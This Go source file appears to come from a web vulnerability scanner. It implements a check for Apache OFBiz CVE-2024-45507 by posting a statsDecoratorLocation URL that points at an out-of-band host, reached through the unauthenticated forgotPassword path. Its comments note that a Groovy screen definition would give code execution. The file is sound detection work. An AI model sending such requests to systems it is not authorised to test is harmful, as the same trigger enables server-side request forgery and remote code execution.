package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(OFBizSSRF{}) }

const ruleOFBizSSRF = "app.ofbiz.cve-2024-45507"

// OFBizSSRF checks Apache OFBiz for CVE-2024-45507 (before 18.12.16):
// /webtools/control/forgotPassword/StatsSinceStart, past the login check,
// loads the screen definition at the URL given in statsDecoratorLocation,
// without credentials: a request to any address, and with a screen
// definition holding Groovy, code on the server.
//
// With --oob only: it posts statsDecoratorLocation=http://<oob host>/...
// and reports the fetch. The out-of-band server answers with nothing
// OFBiz can render, so nothing runs. Validated on 18.12.15 and 18.12.16 in
// test/labs/ofbiz-ssrf.
type OFBizSSRF struct{}

func (OFBizSSRF) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.ofbiz-ssrf",
		Name: "Apache OFBiz StatsSinceStart server-side request (CVE-2024-45507)",
		Description: "With --oob, on OFBiz, posts StatsSinceStart (through forgotPassword) a statsDecoratorLocation on " +
			"the out-of-band host: the fetch means OFBiz loads screen definitions from any URL. Nothing runs.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Affects:       []engine.Affected{{Product: "apache_ofbiz", Versions: []string{"<18.12.16"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "ofbiz", "java", "ssrf", "oob"},
		Rules:         []string{ruleOFBizSSRF},
	}
}

func (OFBizSSRF) Run(ctx context.Context, env *engine.Env) error {
	if env.Settings.OOB == nil {
		return nil
	}
	base := ofbizBase(ctx, env)
	if base == nil {
		return nil
	}
	endpoint := base.ResolveReference(&url.URL{Path: "webtools/control/forgotPassword/StatsSinceStart"}).String()
	loc := finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "statsDecoratorLocation", ParameterIn: "body"}
	sent := &inject.OOBProbe{}
	var payload string
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		return finding.Finding{RuleID: ruleOFBizSSRF, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{
				"request": "StatsSinceStart loaded its screen definition from the out-of-band host, without credentials",
			})}, true
	})
	if !ok {
		return nil
	}
	payload = "statsDecoratorLocation=http://" + host + "/yawast.xml"
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(url.Values{
		"statsDecoratorLocation": {"http://" + host + "/yawast.xml"}}.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ex, err := env.HTTP.Do(req)
	if err == nil {
		sent.Sent(ex)
	}
	return nil
}
